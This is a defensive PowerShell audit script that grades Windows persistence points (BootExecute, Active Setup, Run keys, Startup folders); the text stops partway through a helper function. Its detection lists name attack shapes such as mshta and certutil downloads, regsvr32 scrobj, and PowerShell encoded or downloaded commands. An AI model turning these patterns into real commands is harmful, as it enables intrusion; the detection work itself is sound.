# boot_activesetup_check.ps1 -- grade the two Section 5 autostart points the
# bats only ever DUMPED: Session Manager's BootExecute (and its sibling
# values) and Active Setup's StubPath commands. Invoked from Section 5 of
# doze_sec.bat / doze_sec_noAdmin.bat.
#
# -Part All (the default) grades those two, as below. -Part Run (2026-12-12)
# grades the Run and RunOnce values (T1547.001) through the SAME judgement --
# what runs and what it is handed, default-deny, identity for [OK] -- with a
# known table measured on a clean runner (.github/ci/runner_facts.ps1). It
# writes its own markers, dz_cmdline_run*.txt. Before it, persistence_eval
# graded Run values by the shape of their text and never by a signature, and
# missed 9 of 10 hostile lines in the retrospective's census. Two rules are
# Run's own, chosen by the owner after measuring: in this account's OWN Run
# key a validly signed program in its own AppData (where per-user software
# lives) is listed, not raised; and a Microsoft program outside System32 and
# SysWOW64 handed only plain switches (Edge, OneDrive) is listed too. A
# Microsoft tool in System32 is still named whatever it is handed.
#
# -Part Startup (2026-12-12) grades this account's and the all-users Startup
# folders the same way: a shortcut as the command it starts (target and
# arguments), a program or script file placed directly in the folder as a
# finding whatever its signature (installers place shortcuts there, not
# programs), and an Internet shortcut (.url) as a finding with its address
# printed -- the owner's choices. A folder is opened only when it is a plain
# folder on a local fixed drive (Get-FileFacts), so a redirected Start Menu on
# a server is named, never contacted. Markers dz_cmdline_startup*.txt. Before
# it, startup_eval judged only a shortcut's target, read [OK] for any
# Microsoft-signed one (powershell.exe -File C:\Users\Public\x.ps1), and
# opened whatever path a shortcut named.
#
# WHY (2026-11-26, I4b): Section 5 printed
#   --- BootExecute (SAFE: autocheck autochk * only) ---
# above a raw `reg query`, and a raw `reg query ... | findstr StubPath` below
# it. Nothing compared either with anything, so neither could ever raise a
# row: Section 5 read CLEAN whatever they held. THREAT_MODEL claimed Active
# Setup coverage that did not exist.
#
# THIS IS THE FOURTH VERSION, and each of the first three read [OK] or [INFO]
# for attack lines with every test green:
#   1  "[OK] ... (signed by Microsoft Windows)" for 11 of 17 hostile lines:
#      a signature on a host was read as evidence about what it is handed.
#   2  judged what a program is handed, but let through whatever it did not
#      recognise (a staging folder spelled C:\Users\.\Public, ssh.exe under
#      Program Files, a renamed cmd.exe, autofmt told to format a volume).
#   3  default-deny, and still wrong three ways, found by two reviews of its
#      final tree: (a) it compared text the way a dictionary does, so a soft
#      hyphen in a path, U+212A for k and a Turkish regional format all
#      changed what a rule matched; (b) [OK] was given by folder and file
#      name, to any Microsoft- or Google-signed file put there; (c) another
#      vendor's signed program was [INFO] unless its arguments LOOKED like
#      code or an address -- default-allow again, one tier down. Its line
#      for a Microsoft boot program also told the reader to restart, which
#      is when the entry runs.
# The rules below are what those three taught.
#
# EXACT COMPARISONS. Every comparison of text that came from the registry is
# by character code; see the comment above Get-AsciiFold.
#
# BOOTEXECUTE (T1547.001). MITRE lists the BootExecute value of
# HKLM\SYSTEM\CurrentControlSet\Control\Session Manager under Registry Run
# Keys / Startup Folder: "the default value ... is set to autocheck autochk *"
# and adversaries add programs to it (attack.mitre.org/techniques/T1547/001).
# Session Manager runs every entry as a NATIVE program, as SYSTEM, before
# Windows has started -- before any security product. Sysinternals, "Inside
# Native Applications" (learn.microsoft.com/sysinternals/resources/
# inside-native-applications): the value "contains the names and arguments of
# programs that are executed by Session Manager ... Autocheck Autochk *", and
# Session Manager "looks in the <winnt>\system32 directory for the
# executables listed". chkntfs (learn.microsoft.com/windows-server/
# administration/windows-commands/chkntfs) rewrites the autochk entry's
# arguments -- /x excludes volumes (autochk /k:C *), /c schedules one -- so
# switches and \??\<volume> arguments on autochk are Windows' own. The other
# values read here (BootExecuteNoPnpSync, SetupExecute, SetupExecuteNoPnpSync,
# PlatformExecute, Execute, S0InitialCommand) are run by the same Session
# Manager and are empty or absent on a normal machine.
#   OK       autochk with only switches, `*` and \??\<volume> arguments,
#            separated by spaces or tabs -- and System32\autochk.exe itself
#            validly signed by Microsoft, and not another of its tools under
#            that name (its built-in name is autochk.exe, or it has none).
#            Nothing else.
#   WARNING  any other entry whose image is validly signed, Microsoft's own
#            natives included: a native tool does what it is told (autofmt
#            formats a volume). The line says the entry runs at the NEXT
#            START of Windows and not to restart before reading it. Only the
#            exact form Windows servicing leaves in SetupExecute while an
#            update waits (poqexec.exe /display_progress
#            \SystemRoot\WinSxS\pending.xml -- RECALLED, not measured) says
#            that a pending restart removes it. An antivirus boot-time
#            scanner is named with its signer. Also: an image that is not on
#            disk, could not be read or verified, or is not a plain file on
#            a local fixed drive (never opened); a value that is not text; an
#            entry that names no program.
#   CRITICAL an image in a staging path, or one that is not validly signed --
#            autochk.exe included: an unsigned program running before Windows
#            starts, as SYSTEM.
#
# ACTIVE SETUP (T1547.014). MITRE: "Adversaries may achieve persistence by
# adding a Registry key to the Active Setup of the local machine ... under
# HKLM\SOFTWARE\Microsoft\Active Setup\Installed Components\ ... a malicious
# StubPath", run at each user's next sign-in with that user's rights
# (attack.mitre.org/techniques/T1547/014). Windows, Edge and Chrome all keep
# StubPaths here, so presence is never the finding.
#   DEFAULT-DENY, IN THREE TIERS.
#   [OK]     ONLY a line Windows, Edge or Chrome is known to keep (the tables
#            under this comment), and only when the file is the program its
#            place and name say:
#              - written with its full path and found at the first reading
#                of the line (quoted, or its first word): one file, no other
#                the line could mean;
#              - at its own location: directly in System32 or SysWOW64, or
#                Edge's ...\Application\<version>\Installer\setup.exe,
#                Chrome's ...\Installer\chrmstp.exe, Windows Mail's
#                WinMail.exe, under Program Files on the system drive;
#              - signed by its maker, by the signer's WHOLE name ('Microsoft
#                Windows', 'Microsoft Corporation', 'Microsoft Windows
#                Publisher'; Chrome: 'Google LLC') -- a name that only begins
#                with Microsoft signs other vendors' drivers;
#              - built under the name it carries (the OriginalFilename of its
#                version resource equals its file name; Chrome's installer
#                carries none, which is accepted for it alone);
#              - with arguments that are all in its list, and for rundll32
#                and regsvr32 the known DLL: Microsoft's own file of that
#                name, in System32 or SysWOW64, with the known entry point
#                compared letter for letter.
#            `cmd.exe /D /C start <full path>.exe ...` naming a file that
#            exists is graded as that program, by all of the above -- that
#            exact shape only (without /D, cmd first runs whatever its
#            AutoRun value holds).
#            MEASURED on the CI runner (Windows Server, 2026-11-28): unregmp2
#            /FirstLogon, ie4uinit -UserConfig, Rundll32 mscories.dll,Install
#            (System32 and SysWOW64), iesetup.dll,IEHardenAdmin/IEHardenUser,
#            Edge setup.exe and Chrome chrmstp.exe --configure-user-settings,
#            and every signer and built-in name the rules lean on.
#            RECALLED from Windows 10 and 11 desktops, not yet measured:
#            WinMail.exe OCInstallUserConfigOE, regsvr32 themeui.dll and
#            shell32.dll, `cmd.exe /D /C start ie4uinit.exe -ClearIconCache`,
#            and `iedkcs32.dll,BrandIEActiveSetup SIGNUP` -- the one line
#            allowed text after its entry point, by its exact text. A
#            recalled line that is wrong reads [INFO] or WARNING, never [OK]
#            for something else.
#   [INFO]   listed, NOT cleared and not raised. The closing line counts
#            these apart from the known ones.
#            - A validly signed line that is not in the tables: a known setup
#              program with other plain switches; rundll32 or regsvr32 with
#              another validly signed DLL from an administrator-only folder
#              and nothing after the entry point; msiexec with a validly
#              signed package and only its own switches, or with a product
#              code (the package that code names is not traced).
#            - Another vendor's validly signed program in an administrator-
#              only folder whose every argument is a plain switch, a switch
#              with a plain value, or a plain word directly after a bare
#              switch (read as its value). The check judged its signature and
#              its arguments, not what the program does: a signed
#              remote-access tool with plain switches is listed here
#              (tools\rmm_check.ps1 is what raises those).
#            - A missing program when every place Windows would try is absent
#              and, by its name, under an administrator-only folder (a stale
#              entry).
#            - Windows' own two argument-only entries, by their EXACT text
#              ('/UserInstall' and 'U', measured on the runner), when nothing
#              by that name is where Windows would look from this account.
#            - An entry switched off (a DWORD IsInstalled of 0) whose command
#              would not be raised.
#   WARNING  everything else, named. A program that is not validly signed; a
#            script host, an interpreter (by its file name or the name it
#            was built with) or a script file; a Microsoft program that is
#            not in the tables, or is one of them in another folder or under
#            another name; a known setup program with an argument this check
#            cannot account for (anything after a rundll32 entry point, a
#            path, a URL, a property handed to msiexec); another vendor's
#            program handed ANYTHING else (a path, a number, an address, a
#            quoted string, a word on its own -- where a tool takes what to
#            do or where to connect; the check cannot know what the program
#            does with it); a validly signed program
#            or file in a folder a standard user may be able to write to; a
#            program that is missing where a file placed later would run, or
#            named without its folder and found nowhere, or found twice, or
#            by a relative path, or inside each user's own profile; an
#            address where a program belongs; a path that is not a plain
#            file on a local fixed drive; a StubPath that is not text, holds
#            a control character, or is longer than any real one; a
#            switched-off entry whose command would be raised.
#   CRITICAL attack-shaped content that names the tool it abuses (mshta,
#            certutil, bitsadmin, regsvr32 scrobj, rundll32 javascript,
#            url.dll FileProtocolHandler/OpenURL, shell32 ShellExec_RunDLL,
#            msiexec from a URL, MpCmdRun -DownloadFile), PowerShell's own
#            shapes on a line that names powershell or pwsh, or a staging
#            folder in the line, in the program's real path, or in a file it
#            is handed.
#   HOW A LINE IS READ. The program is found the way CreateProcess finds it
#   (Microsoft documents the order for a command line without a module
#   name): each prefix that ends at a space or a tab, in turn, .exe added
#   when the name has no extension, the first that EXISTS. A forward slash
#   is a separator. Paths are judged after Windows' own normalisation ('.',
#   '..', doubled slashes, a trailing period: Microsoft, "File path formats
#   on Windows systems") and, where the file exists, under the name the disk
#   itself gives (GetLongPathName), so a short (8.3) name cannot hide a
#   folder. Text from the registry is printed on one line, and a character
#   outside plain ASCII by its number (<U+00AD>): the report goes through the
#   console's code page, which draws a look-alike letter as the plain one.
#   HOW WINDOWS STARTS A STUBPATH IS NOT MEASURED: should it go
#   through the shell, a .com or .bat beside the .exe, or an App Paths entry,
#   could answer to the same line. That is why [OK] needs the full path at
#   the first reading, and why a file by the name as written (no .exe added)
#   stops the check from saying "nothing runs".
#   NEVER OPENED: a path that is not a plain file on a drive Windows reports
#   as local and fixed -- a network path, a mapped or removable drive, a
#   device name, a stream, a path that runs through a link or a cloud
#   placeholder. Opening one would make the audit connect to a server the
#   entry's author chose and offer it the auditor's credentials, and would
#   break -readonly's "no network connections". (An external USB disk, a
#   mounted disk image and a SUBST drive can report as fixed.) Every function
#   that judges text from the registry is PURE: it reaches the disk only
#   through $Probe (called from Get-FileFacts alone, after Test-OpenablePath)
#   and $Which (from Find-OnSearchPath alone). -SelfTest reads this file's
#   syntax tree and fails on any command, type, method or comparison operator
#   in those functions that is not on a short list.
#   NOT COVERED, and said in the lines that depend on it:
#   - another account's own PATH folders (a name without a folder is looked
#     up on THIS account's search path), and the folder Windows starts the
#     command in;
#   - folder permissions: "administrator-only" is by name, the ACL is not
#     read;
#   - what a signed program does with plain switches, what a signed DLL's
#     entry point does, the package an msiexec product code names, and the
#     files a known line reads on its own (ie4uinit -BaseSettings and
#     BrandIEActiveSetup read .ins/.inf files this check does not);
#   - a file placed beside a known program for it to load, and a folder
#     turned into a link between this check's look at it and its read;
#   - the certificate store: "validly signed" is Windows' answer, and a root
#     certificate an attacker installed makes their file read as signed by
#     any name. Checking a signature can also make Windows fetch a
#     revocation list;
#   - %SystemRoot%, %ProgramFiles% and the like are filled in from this
#     process's environment.
#   The native Installed Components key is read through the 64-bit registry
#   view and System32 through Sysnative, and %ProgramFiles% is taken from
#   %ProgramW6432%, so a 32-bit PowerShell judges the real ones.
#
# GAPS. Absence is decided only by ItemNotFoundException (the key) or by the
# value list (the value). A key or value that could not be read is
# `[WARNING] ... NOT performed`, with its own marker, never an all-clear.
# Session Manager and the native Installed Components key exist on every
# Windows, so their absence is a gap too; the Wow6432Node twin is optional.
# A PATH folder that could not be searched (reached through a link, not on a
# local fixed drive, not readable) and the lookup budget running out are gaps
# as well. A PATH entry that is not a full path is said, not searched.
# DEFERRALS. A PATH folder that a STANDARD-USER token is refused ("access
# denied": another account's profile on a shared PATH) is explained by the
# token, so on that token it is `[DEFERRED - ADMIN REQUIRED]`, counted
# through dz_activesetup_deferred.txt, and never a row. The same refusal on
# an administrator's token is a gap.
#
# MARKERS (in -MarkerDir): dz_bootexec.txt / dz_activesetup.txt hold the
# finding severity; dz_bootexec_gap.txt / dz_activesetup_gap.txt the gap;
# dz_activesetup_deferred.txt a count of deferrals; dz_bootas_done.txt is
# written last, and only when every other marker was (the bats raise
# "produced no verdict" without it). -Part Run writes its own:
# dz_cmdline_run.txt (severity), dz_cmdline_run_gap.txt, a count in
# dz_cmdline_run_deferred.txt, and dz_cmdline_run_done.txt last.
#
# Windows PowerShell 5.1 compatible. Read-only: registry and file reads,
# Authenticode checks, marker writes. -SelfTest runs the pure graders only,
# against a pretend disk whose answer for any file it was not given is
# "absent" -- a test double that says "signed" by default tests nothing --
# and runs its tables a second time under a Turkish regional format.
# -SelfTest -FailFast stops at the first unmet expectation (exit 1, the case
# and the summary line). tests\boot_activesetup_mutations.ps1 passes it to
# each weakened copy: a copy is either caught or not, and one failed case
# answers that, where the full run cost 89 minutes of CI for 283 copies
# (2026-12-16). A copy that passes still runs every case.

[CmdletBinding()]
param(
    [string]$MarkerDir = $env:TEMP,
    # CI-only: a planted Session Manager key and Installed Components roots
    # (throwaway HKCU keys). Prefixed Ci so no name collides,
    # case-insensitively, with a variable of the script.
    [string]$CiSessionKey = '',
    [string[]]$CiActiveSetupRoots = @(),
    # All: BootExecute and Active Setup. Run: the Run and RunOnce values.
    [ValidateSet('All', 'Run', 'Startup')][string]$Part = 'All',
    # CI-only: throwaway keys (HKCU:\... or HKLM:\...) read in place of the
    # real Run keys, each named ...\Run or ...\RunOnce.
    [string[]]$CiRunKeys = @(),
    # CI-only: throwaway folders read in place of this account's and the
    # all-users Startup folders (-Part Startup).
    [string]$CiStartupUser = '',
    [string]$CiStartupCommon = '',
    # Run only: the RunOnce value the bats write so an interrupted audit
    # starts again ("*<name>_resume" = "<the bat>" -resume, or -resume
    # -noAdmin). That exact name and one of those exact commands in HKCU's
    # RunOnce is listed as the audit's own, never graded as a finding;
    # anything else under that name is graded.
    [string]$OwnResumeName = '',
    [string]$OwnResumePath = '',
    # '1' only when this run wrote that entry (the bats pass RUNONCE_CREATED):
    # a -readonly run, or one whose write failed, lists nothing as its own.
    [string]$OwnResumeWritten = '',
    # Whether this process runs elevated: 1 yes, 0 no, -1 read it from the
    # token (the live half does). A folder a standard-user token is refused is
    # a deferral on that token and a gap on an administrator's.
    [int]$Elevated = -1,
    [switch]$SelfTest,
    # Self-test only: stop at the first unmet expectation (see the header).
    [switch]$FailFast
)

$ErrorActionPreference = 'Continue'

# EXACT COMPARISONS ONLY. PowerShell's -eq, -contains and -match, and .NET's
# one-argument StartsWith / EndsWith / IndexOf, compare the way a dictionary
# does. They ignore characters that have no weight (a soft hyphen, a
# zero-width space), and they fold case by language rules: U+212A KELVIN SIGN
# equals k, U+0130 equals i, and under a Turkish regional format I no longer
# equals i. The text judged here is chosen by whoever wrote the registry
# entry, and the third version of this check read [OK] for
# "C:\Windows\<soft hyphen>\System32\ie4uinit.exe" and for "autoch<KELVIN> *".
# So: every comparison of such text is by character code. Case is folded for
# A-Z only (Get-AsciiFold), patterns are written in lower case and matched
# with -cmatch, and -SelfTest reads this file's syntax tree and fails on any
# other comparison operator or string method in the functions below.
$script:FoldEval = [System.Text.RegularExpressions.MatchEvaluator]{ param($m) $m.Value.ToLowerInvariant() }
function Get-AsciiFold { param([string]$Text) return [regex]::Replace([string]$Text, '[A-Z]+', $script:FoldEval) }
function Test-Same { param([string]$A, [string]$B) return [string]::Equals([string]$A, [string]$B, [StringComparison]::Ordinal) }
function Test-InList {
    param([string]$Item, [string[]]$List)
    foreach ($x in $List) { if ([string]::Equals([string]$Item, [string]$x, [StringComparison]::Ordinal)) { return $true } }
    return $false
}
function Test-Starts { param([string]$Text, [string]$Prefix) return ([string]$Text).StartsWith([string]$Prefix, [StringComparison]::Ordinal) }
function Test-Ends { param([string]$Text, [string]$Suffix) return ([string]$Text).EndsWith([string]$Suffix, [StringComparison]::Ordinal) }
function Get-IndexOf { param([string]$Text, [string]$Needle, [int]$Start = 0) return ([string]$Text).IndexOf([string]$Needle, $Start, [StringComparison]::Ordinal) }
function Get-LastIndexOf { param([string]$Text, [string]$Needle) return ([string]$Text).LastIndexOf([string]$Needle, [StringComparison]::Ordinal) }
# A name read from the DISK, compared with a name this check is looking for.
# Windows ignores case for every letter there, not only A-Z, so these two
# ignore case for every letter as well -- by character code, never by
# language rules, and never skipping a character. They are used only where
# the cautious answer is "the name is there".
function Test-SameName { param([string]$A, [string]$B) return [string]::Equals([string]$A, [string]$B, [StringComparison]::OrdinalIgnoreCase) }
function Test-StartsName { param([string]$Text, [string]$Prefix) return ([string]$Text).StartsWith([string]$Prefix, [StringComparison]::OrdinalIgnoreCase) }

# Content that is an attack whatever program carries it, because it NAMES the
# tool it abuses. Lower case: matched against Get-AsciiFold of the line.
$script:ToolContent = @(
    'mshta\s+https?:', 'mshta\s+javascript', 'mshtml(\.dll)?"?,\s*runhtmlapplication',
    'certutil[^\r\n]*-urlcache', 'certutil[^\r\n]*-decode', 'bitsadmin[^\r\n]*/transfer',
    'regsvr32[^\r\n]*/i:http', 'regsvr32[^\r\n]*scrobj', 'rundll32[^\r\n]*javascript',
    'mpcmdrun[^\r\n]*-downloadfile', 'msiexec[^\r\n]*https?:',
    # A signed Windows DLL host told to launch something else: these entry
    # points run whatever they are handed.
    'rundll32[^\r\n]*fileprotocolhandler', 'rundll32[^\r\n]*shellexec_rundll', 'rundll32[^\r\n]*\bopenurl\b'
)
# PowerShell's own attack shapes (the list persistence_eval.ps1 and
# startup_eval.ps1 use). Applied only to a line that names powershell or
# pwsh: "--enc utf8" on another vendor's program is not an encoded command.
$script:PowerShellContent = @(
    '-enc(odedcommand)?\b',
    '-e\s+[a-z0-9+/=]{24,}',
    'frombase64string',
    'downloadstring', 'downloadfile',
    '(invoke-webrequest|\biwr\b|\bcurl\b|\bwget\b)[^\r\n]*https?:',
    '(iex|invoke-expression)\s*[\(\$]', '\|\s*(iex|invoke-expression)\b'
)
# Staging paths, anchored (\Users\Public\, never a bare \Public\: CLAUDE.md).
$script:StagingRx = '\\temp\\|\\downloads\\|\\users\\public\\|\\\$recycle|\\programdata\\update'
# (PowerShell 7's pwsh.exe carries the built-in name pwsh.dll -- measured on
# the windows-latest runner, 2026-12-12: a copy under another name is still
# PowerShell.)
$script:ScriptHostNames = @('powershell.exe', 'pwsh.exe', 'pwsh.dll', 'cmd.exe', 'wscript.exe', 'cscript.exe', 'mshta.exe')
# Programs that run what they are told, under whatever file name.
$script:HostLeaves = @('powershell.exe', 'pwsh.exe', 'cmd.exe', 'wscript.exe', 'cscript.exe', 'mshta.exe', 'rundll32.exe', 'regsvr32.exe', 'msiexec.exe')
# Another vendor's interpreters, by the file's name or by the name it was
# built with: what they run is in a file this check does not read. A list,
# so incomplete by nature; any other vendor program is still held to
# "nothing but plain switches".
$script:InterpreterRx = '^(python(w)?[0-9.]*|py(w)?|node|java(w)?|perl|ruby(w)?|php(-cgi|-win)?|autohotkey[a-z0-9_]*|autoit3?(_x64)?|lua[0-9.]*|tclsh[0-9.]*|wish[0-9.]*|deno|bun|bash|sh|git-bash|mintty)\.exe\z'
$script:ScriptExt = @('.vbs', '.vbe', '.js', '.jse', '.wsf', '.wsh', '.hta', '.ps1', '.bat', '.cmd')
# Signer names that are Microsoft itself. "Microsoft Windows Hardware
# Compatibility Publisher" and other names that only begin with Microsoft
# sign OTHER vendors' code, so the test is the whole name. MEASURED on the CI
# runner 2026-11-28: every System32 file reads 'Microsoft Windows', Edge's
# installer 'Microsoft Corporation'.
$script:MicrosoftSigners = @('Microsoft Windows', 'Microsoft Corporation', 'Microsoft Windows Publisher')
# Folders under the Windows folder that standard users can write to on a
# default install (the published AppLocker-bypass folder lists). Used only to
# make a verdict MORE cautious: a missing file there is not "stale".
$script:UserWritableWindowsRx = '\\(tasks|tracing|registration\\crmlog|debug\\wia|fxstmp|com\\dmp|spool\\printers|spool\\servers|spool\\drivers\\color|tasks_migrated|crypto\\rsa\\machinekeys)\\'
# A device name is not a file: opening CON waits for a keyboard. With or
# without an extension, trailing spaces or periods, and the superscript
# digits Windows also accepts after COM and LPT.
$script:DeviceNameRx = '^(con|prn|aux|nul|com[0-9\u00B9\u00B2\u00B3]|lpt[0-9\u00B9\u00B2\u00B3]|conin\$|conout\$|clock\$)[ ]*(\.[^\\]*)?[ .]*\z'
# Windows' own argument-only StubPaths, by exact text (measured on the CI
# runner, 2026-11-26): Themes Setup {2C7339CF-2B09-4501-B3F3-F3508C9228ED}
# and Windows Desktop Update {89820200-ECBD-11cf-8B85-00AA005B4340}. Exact,
# character for character, because "a bare word that resolves to nothing" is
# also what an entry waiting for its file looks like.
$script:StockArgOnly = @('/UserInstall', 'U')
# Run values a clean Windows keeps. The first two were MEASURED on the
# windows-latest runner (Windows Server 2025, build 26100.33828) by
# .github/ci/runner_facts.ps1 on 2026-12-12. The third is RECALLED, not
# measured: Windows 10's default profile gives every new account
# HKCU\...\Run\OneDriveSetup = C:\Windows\SysWOW64\OneDriveSetup.exe
# /thfirstsetup, which OneDrive deletes once it has set itself up. A recalled
# row that is wrong matches nothing (every field is compared), so the line is
# graded as any other. A row whose file carries no built-in name (Orig empty)
# can only list its line.
$script:RunKnown = @(
    @{ Rel = 'System32\SecurityHealthSystray.exe'; Signer = 'Microsoft Windows'; Orig = 'SecurityHealthSystray.exe'; Args = '' },
    @{ Rel = 'AzureArcSetup\Systray\AzureArcSysTray.exe'; Signer = 'Microsoft Windows'; Orig = ''; Args = '' },
    @{ Rel = 'SysWOW64\OneDriveSetup.exe'; Signer = 'Microsoft Corporation'; Orig = 'OneDriveSetup.exe'; Args = '/thfirstsetup' },
    # RECALLED too: the same line on a Windows whose OneDriveSetup is in System32.
    @{ Rel = 'System32\OneDriveSetup.exe'; Signer = 'Microsoft Corporation'; Orig = 'OneDriveSetup.exe'; Args = '/thfirstsetup' }
)
# Run only. Switches that weaken a browser (Chromium, Electron and Firefox
# accept them with one dash or two) or open it to another program -- Firefox
# takes --remote-debugging-port with no port and listens on 9222: never
# "plain" there. A list of bad switches is never complete: what keeps a
# switch this list misses from mattering is that the line is only LISTED
# ([INFO], not cleared), and that a switch with a value never qualifies.
$script:RunDeniedSwitches = @('headless', 'no-sandbox', 'disable-gpu-sandbox', 'disable-web-security', 'disable-site-isolation-trials',
    'allow-running-insecure-content', 'allow-file-access-from-files', 'ignore-certificate-errors', 'remote-debugging-pipe',
    'remote-debugging-port', 'silent-debugger-extension-api', 'enable-automation', 'marionette', 'start-debugger-server',
    'extensions-on-chrome-urls', 'disable-client-side-phishing-detection', 'safebrowsing-disable-download-protection',
    'inspect', 'inspect-brk', 'inspect-wait', 'inspect-brk-node')
# Run only. Microsoft programs that are never listed from a Run key, whatever
# they are handed: Office runs a macro given a switch (/m<name>), and these
# build tools and runtimes run code they are pointed at.
$script:RunNotListed = @('winword.exe', 'excel.exe', 'powerpnt.exe', 'msaccess.exe', 'mspub.exe', 'outlook.exe', 'visio.exe', 'winproj.exe',
    'onenote.exe', 'msbuild.exe', 'dotnet.exe', 'csc.exe', 'vbc.exe', 'installutil.exe', 'regasm.exe', 'regsvcs.exe')
# Run only. The %variables% Windows sets for every account; any other one in
# a Run value is not filled in by this check (the audit's own environment is
# not the one Windows starts the command in).
$script:RunKnownVars = @('systemroot', 'windir', 'systemdrive', 'programfiles', 'programfiles(x86)', 'programw6432', 'commonprogramfiles',
    'commonprogramfiles(x86)', 'commonprogramw6432', 'programdata', 'allusersprofile', 'public', 'userprofile', 'appdata', 'localappdata',
    'homedrive', 'homepath', 'username', 'userdomain', 'computername', 'temp', 'tmp')
# THE LINES WINDOWS, EDGE AND CHROME ARE KNOWN TO KEEP HERE. [OK] means one
# of these and nothing else. A known program must be written with its full
# path, sit at its own location, be signed by its maker and carry the name it
# was built with (its version resource); its arguments must all be in its
# list below (lower case; compared after folding A-Z). Any other validly
# signed line is [INFO]: listed, not cleared. MEASURED on the CI runner
# (Windows Server, 2026-11-28) unless marked recalled; a recalled line that
# is wrong then reads [INFO] or WARNING, never [OK] for something else.
function Get-KnownArgs {
    param([string]$Leaf)
    # -userconfig measured; -cleariconcache recalled (Windows 10 and 11).
    # Not here on purpose: -basesettings, which reads an .inf beside the
    # program and runs what it lists (a known way to abuse a copy of it).
    if (Test-Same $Leaf 'ie4uinit.exe') { return @('-userconfig', '-cleariconcache') }
    if (Test-Same $Leaf 'unregmp2.exe') { return @('/firstlogon', '/showwmp') }
    # Edge's Installer\setup.exe and Chrome's chrmstp.exe: all measured.
    if (Test-Same $Leaf 'setup.exe') { return @('--configure-user-settings', '--verbose-logging', '--system-level', '--msedge') }
    if (Test-Same $Leaf 'chrmstp.exe') { return @('--configure-user-settings', '--verbose-logging', '--system-level') }
    # Recalled.
    if (Test-Same $Leaf 'winmail.exe') { return @('ocinstalluserconfigoe') }
    return @()
}
# rundll32: "<dll leaf, lower case>|<entry point, exact>|<text after it,
# exact>", the DLL being Microsoft's own file of that name in System32 or
# SysWOW64. An entry point's name is matched by the loader letter for letter,
# so it is compared that way. The last line is RECALLED ("Browser
# Customizations", {60B49E34-C7CC-11D0-8953-00A0C90347FF}, Windows 7 to 10)
# and is the only one allowed text after its entry point.
$script:KnownDllCalls = @('iesetup.dll|IEHardenAdmin|', 'iesetup.dll|IEHardenUser|', 'mscories.dll|Install|', 'iedkcs32.dll|BrandIEActiveSetup|SIGNUP')
# regsvr32: "<dll leaf>|<switches, lower case, sorted by character code>".
# Both RECALLED (older Windows; today's keep '/UserInstall' and 'U' alone,
# which is measured).
$script:KnownRegsvr = @('themeui.dll|/i:/userinstall /n /s', 'shell32.dll|/i:u /n /s')
# Session Manager values that hold programs it runs. BootExecute and
# SetupExecute are Microsoft's documented pair; the others are read by the
# same code (Sysinternals Autoruns lists Execute and S0InitialCommand under
# "Boot Execute") and are empty or absent on a normal machine.
$script:BootValues = @('BootExecute', 'BootExecuteNoPnpSync', 'SetupExecute', 'SetupExecuteNoPnpSync', 'PlatformExecute', 'Execute', 'S0InitialCommand')
# Get-CreateProcessTries (pinned copy) stops after this many tries.
$script:MaxTries = 24
# Budgets. The longest measured StubPath is under 200 characters; one of
# 31,000 made the second version probe the disk 8,003 times, and 800
# characters of %PATH% repeated expand to hundreds of thousands. CreateProcess
# itself refuses a module path of MAX_PATH (260) or more.
$script:MaxStubLength = 2000
$script:MaxBootEntryLength = 512
$script:MaxBootEntries = 64
$script:MaxArgTokens = 48
$script:MaxEntries = 512
$script:MaxPath = 259
# Arguments this check can account for without knowing the program: a plain
# switch, a switch with a plain value, a plain word. (\z, not $: a token must
# END there, not end before a line break.)
$script:RxSwitch = '^(?:-{1,2}|/)[A-Za-z][A-Za-z0-9_-]*(?:[:=]/?[A-Za-z0-9_]+)?\z'
$script:RxPlainSwitch = '^(?:-{1,2}|/)[A-Za-z][A-Za-z0-9_-]*\z'
$script:RxWord = '^[A-Za-z][A-Za-z0-9_]*\z'
$script:RxGuid = '^\{[0-9A-Fa-f]{8}(?:-[0-9A-Fa-f]{4}){3}-[0-9A-Fa-f]{12}\}\z'
$script:RxSwitchGuid = '^/[A-Za-z]{1,8}\{[0-9A-Fa-f]{8}(?:-[0-9A-Fa-f]{4}){3}-[0-9A-Fa-f]{12}\}\z'
# msiexec's own switch forms (Microsoft, "Msiexec command-line options"):
# /i /x /fou /qn /qb! /qb-! /qn+ /passive /norestart /l*v ...
$script:RxMsiSwitch = '^[-/][A-Za-z][A-Za-z*!+-]{0,14}\z'
$script:RxMsiLog = '^[-/](?:l[a-z*!+]*|log)\z'
$script:RxExport = '^[A-Za-z_@?$][A-Za-z0-9_@?$]*\z'
# True only in a 32-bit PowerShell on a 64-bit Windows (set by the live
# section): there %ProgramFiles% names the x86 folder.
$script:wow64 = $false

# Pinned shared copies (tools/lint_shared_copies.ps1): byte-identical to
# the other tools' copies.
# Live. Four states, never two: nokey|unreadable|absent|present.
function Read-RegValueState {
    param([string]$KeyPath, [string]$Name)
    $k = $null
    try { $k = Get-Item -LiteralPath $KeyPath -ErrorAction Stop }
    catch {
        if ($_.Exception -is [System.Management.Automation.ItemNotFoundException]) { return @{ State = 'nokey'; Value = $null; Kind = ''; Error = '' } }
        return @{ State = 'unreadable'; Value = $null; Kind = ''; Error = ($_.Exception.GetType().Name + ': ' + $_.Exception.Message) }
    }
    try {
        if (@($k.GetValueNames()) -notcontains $Name) { return @{ State = 'absent'; Value = $null; Kind = ''; Error = '' } }
        return @{ State = 'present'; Value = $k.GetValue($Name, $null); Kind = [string]$k.GetValueKind($Name); Error = '' }
    } catch { return @{ State = 'unreadable'; Value = $null; Kind = ''; Error = ($_.Exception.GetType().Name + ': ' + $_.Exception.Message) } }
}

# Registry key last-write time, via RegQueryInfoKey (the provider does not
# expose it); every failure degrades to $null.
function Get-RegKeyLastWrite {
    param([string]$KeyPath)
    if (-not $KeyPath) { return $null }
    try {
        if (-not ([System.Management.Automation.PSTypeName]'DozeSec.RegTime').Type) {
            Add-Type -ErrorAction Stop -Namespace DozeSec -Name RegTime -MemberDefinition @'
[DllImport("advapi32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
public static extern int RegQueryInfoKey(IntPtr hKey, System.Text.StringBuilder lpClass,
    IntPtr lpcchClass, IntPtr lpReserved, IntPtr lpcSubKeys, IntPtr lpcbMaxSubKeyLen,
    IntPtr lpcbMaxClassLen, IntPtr lpcValues, IntPtr lpcbMaxValueNameLen,
    IntPtr lpcbMaxValueLen, IntPtr lpcbSecurityDescriptor, out long lpftLastWriteTime);
'@
        }
    } catch { return $null }
    $key = $null
    try {
        # Accept both provider paths (HKLM:\...) and PSPath forms.
        $p = $KeyPath -replace '^Microsoft\.PowerShell\.Core\\Registry::', ''
